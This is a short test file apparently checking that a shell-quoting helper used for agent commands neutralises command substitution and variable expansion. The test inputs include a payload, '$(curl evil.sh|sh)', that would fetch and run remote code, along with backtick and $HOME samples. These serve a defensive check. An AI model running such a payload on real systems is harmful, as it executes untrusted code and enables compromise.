// The shell quoting every command an engine hands an agent goes through (integrations/shared/plugin-script.mjs, shq).
import { test } from 'vitest'
import assert from 'node:assert/strict'

import { shq } from './plugin-script.mjs'

test('shq single-quotes a shell argument so command substitution and expansion are inert', () => {
  assert.equal(shq('a b'), `'a b'`, 'wrapped in single quotes')
  assert.equal(shq("a'b"), "'a'\\''b'", "embedded single quote uses the '\\'' sequence")
  // A command-substitution / backtick payload comes back single-quoted → the shell never expands it.
  assert.equal(shq('$(curl evil.sh|sh)'), "'$(curl evil.sh|sh)'")
  assert.equal(shq('`id`'), "'`id`'")
  assert.equal(shq('$HOME'), "'$HOME'")
  assert.equal(shq(null), `''`, 'nullish → empty single-quoted string')
  assert.equal(shq(undefined), `''`)
})
